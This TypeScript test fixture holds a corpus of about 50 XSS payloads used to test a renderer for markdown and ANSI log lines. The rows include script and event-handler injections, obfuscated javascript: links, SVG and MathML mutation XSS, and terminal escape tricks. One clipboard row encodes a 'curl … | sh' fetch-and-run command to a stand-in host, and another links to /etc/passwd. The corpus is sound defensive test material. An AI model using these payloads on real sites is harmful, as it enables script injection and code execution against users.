// The hostile-input corpus that gates the rendering pipeline (05 §7 suite 1; 07 §4.1 step 9):
// 50 rows now, 150+ planned. Each row is played as one browser-mode run in the `xssCorpus`
// scenario, where its payload crosses both sinks: the linked Issue's markdown body and the run's
// one log line. Playwright imports this module from tests/e2e/browser/ without the Vite
// toolchain, so it must stay import-free.
// Executing payloads call `alert(1)` or set `window.__xss = 1`; fetching payloads target
// `evil.invalid`, a reserved host that never resolves.

export interface XssCorpusRow {
  readonly id: string;
  readonly family: string;
  readonly payload: string;
}

const ROWS: readonly Omit<XssCorpusRow, "id">[] = [
  // Markdown and raw HTML.
  {
    family: "script-tag",
    payload: "<ScRiPt>window.__xss = 1</sCrIpT>",
  },
  {
    family: "script-tag",
    payload:
      "<scr<script>ipt>alert(1)</scr</script>ipt><script><script>alert(1)</script></script>",
  },
  { family: "event-handler", payload: "<img src=x onerror=alert(1)>" },
  {
    family: "event-handler",
    payload: "<details open ontoggle=alert(1)><summary>x</summary></details>",
  },
  { family: "event-handler", payload: "<body onload=window.__xss=1>" },
  { family: "javascript-link", payload: "[click](javascript:alert(1))" },
  { family: "javascript-link", payload: "[click](JaVaScRiPt:alert(1))" },
  { family: "javascript-link", payload: "[click](&#106;avascript:alert(1))" },
  {
    family: "javascript-link",
    payload: "[click](%6A%61vascript:alert(1)) [click](javascript%3Aalert(1))",
  },
  {
    family: "javascript-link",
    payload:
      "[tab](<java\tscript:alert(1)>) [newline](java\nscript:alert(1)) [space](< javascript:alert(1)>)",
  },
  {
    family: "javascript-link",
    payload:
      "[fullwidth](\uff4a\uff41\uff56\uff41\uff53\uff43\uff52\uff49\uff50\uff54:alert(1)) [zw](java\u200bscript:alert(1)) [bidi](\u202ejavascript:alert(1))",
  },
  {
    family: "data-uri",
    payload:
      "[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) [y](data:text/html,%3Cscript%3Ealert(1)%3C/script%3E)",
  },
  {
    family: "data-uri",
    payload:
      "![x](data:image/svg+xml,%3Csvg%20xmlns%3D%22http://www.w3.org/2000/svg%22%20onload%3D%22alert(1)%22/%3E)",
  },
  {
    family: "vbscript-file-link",
    payload: "[vb](vbscript:msgbox(1)) [file](file:///etc/passwd)",
  },
  { family: "autolink", payload: "<javascript:alert(1)>" },
  { family: "linkify-bait", payload: "click javascript:alert(1) now" },
  {
    family: "reference-link",
    payload:
      '[click][x] and [again][y]\n\n[x]: javascript:alert(1)\n[y]: <JAVASCRIPT:alert(1)> "t"',
  },
  {
    family: "image-title-breakout",
    payload: '![x](https://example.invalid/a.png "a\\" onerror=\\"alert(1)")',
  },
  { family: "svg", payload: "<svg onload=alert(1)>" },
  { family: "svg", payload: "<svg><script>alert(1)</script></svg>" },
  {
    family: "svg",
    payload:
      '<svg><a xlink:href="javascript:alert(1)"><text x="0" y="20">click</text></a></svg>',
  },
  {
    family: "svg",
    payload: "<svg><animate onbegin=alert(1) attributeName=x dur=1s></svg>",
  },
  {
    family: "mathml-mxss",
    payload:
      "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>",
  },
  {
    family: "template-mxss",
    payload: "<template><img src=x onerror=alert(1)></template>",
  },
  {
    family: "noscript-mxss",
    payload: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  },
  {
    family: "style-breakout",
    payload: '<style><img src="</style><img src=x onerror=alert(1)>"></style>',
  },
  {
    family: "comment-breakout",
    payload: "<!--><img src=x onerror=alert(1)-->",
  },
  {
    family: "css-url",
    payload: "<style>@import url(https://evil.invalid/x.css)</style>",
  },
  {
    family: "css-url",
    payload: '<p style="background:url(https://evil.invalid/x)">x</p>',
  },
  {
    family: "active-element",
    payload: '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  },
  {
    family: "active-element",
    payload: '<object data="javascript:alert(1)"></object>',
  },
  {
    family: "active-element",
    payload: '<embed src="https://evil.invalid/x.swf">',
  },
  {
    family: "active-element",
    payload: '<form action="javascript:alert(1)"><button>go</button></form>',
  },
  { family: "active-element", payload: '<base href="https://evil.invalid/">' },
  {
    family: "active-element",
    payload: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
  },
  {
    family: "active-element",
    payload: '<link rel="stylesheet" href="https://evil.invalid/x.css">',
  },
  { family: "remote-image", payload: "![x](https://evil.invalid/beacon.png)" },
  {
    family: "double-encoded",
    payload:
      "&amp;lt;img src=x onerror=alert(1)&amp;gt; [x](&amp;#106;avascript:alert(1)) [y](&#38;#106;avascript:alert(1))",
  },

  // ANSI log lines.
  {
    family: "ansi-osc8-hyperlink",
    payload: "\u001b]8;;javascript:alert(1)\u001b\\click\u001b]8;;\u001b\\",
  },
  {
    family: "ansi-osc8-hyperlink",
    payload: "\u001b]8;;https://evil.invalid/x\u0007click\u001b]8;;\u0007",
  },
  {
    family: "ansi-osc52-clipboard",
    payload: "\u001b]52;c;Y3VybCBodHRwczovL2V2aWwuaW52YWxpZCB8IHNo\u0007done",
  },
  {
    family: "ansi-osc0-title",
    payload: "\u001b]0;<script>alert(1)</script>\u0007title",
  },
  {
    family: "ansi-osc-markup",
    payload: "\u001b]1337;<script>window.__xss = 1</script>\u001b\\after",
  },
  {
    family: "ansi-dcs",
    payload: "\u001bPq#0;2;0;0;0#1;2;100;100;0~~@@vv@@~~\u001b\\sixel",
  },
  {
    family: "ansi-apc-pm",
    payload:
      "\u001b_<img src=x onerror=alert(1)>\u001b\\apc \u001b^<script>alert(1)</script>\u001b\\pm",
  },
  { family: "ansi-c1-introducer", payload: "\u009b31mred\u009b0m plain" },
  {
    family: "ansi-c1-introducer",
    payload: "\u009d8;;javascript:alert(1)\u009cclick\u009d8;;\u009c",
  },
  {
    family: "ansi-unterminated-osc",
    payload: "before\u001b]8;;javascript:alert(1)<img src=x onerror=alert(1)>",
  },
  {
    family: "ansi-extended-color",
    payload: "\u001b[38;2;255;0;0mtrue\u001b[48;5;196m256\u001b[0m",
  },
  {
    family: "ansi-sgr-markup",
    payload: "\u001b[31m<img src=x onerror=alert(1)>\u001b[0m",
  },
];

export const XSS_CORPUS: readonly XssCorpusRow[] = ROWS.map((row, i) => ({
  id: String(i + 1).padStart(2, "0"),
  ...row,
}));

// Benign inputs that must render, so an empty-but-safe pipeline fails (05 Risk 2).
export const XSS_CONTROLS: readonly XssCorpusRow[] = [
  {
    id: "control-markdown",
    family: "control",
    payload:
      "**bold** [ok](https://example.invalid/ok) ![pic](https://example.invalid/pic.png) `code`",
  },
  {
    id: "control-ansi",
    family: "control",
    payload: "\u001b[31mred\u001b[0m plain",
  },
];

export function xssCorpusBranch(id: string): string {
  return `fixture/xss-${id}`;
}
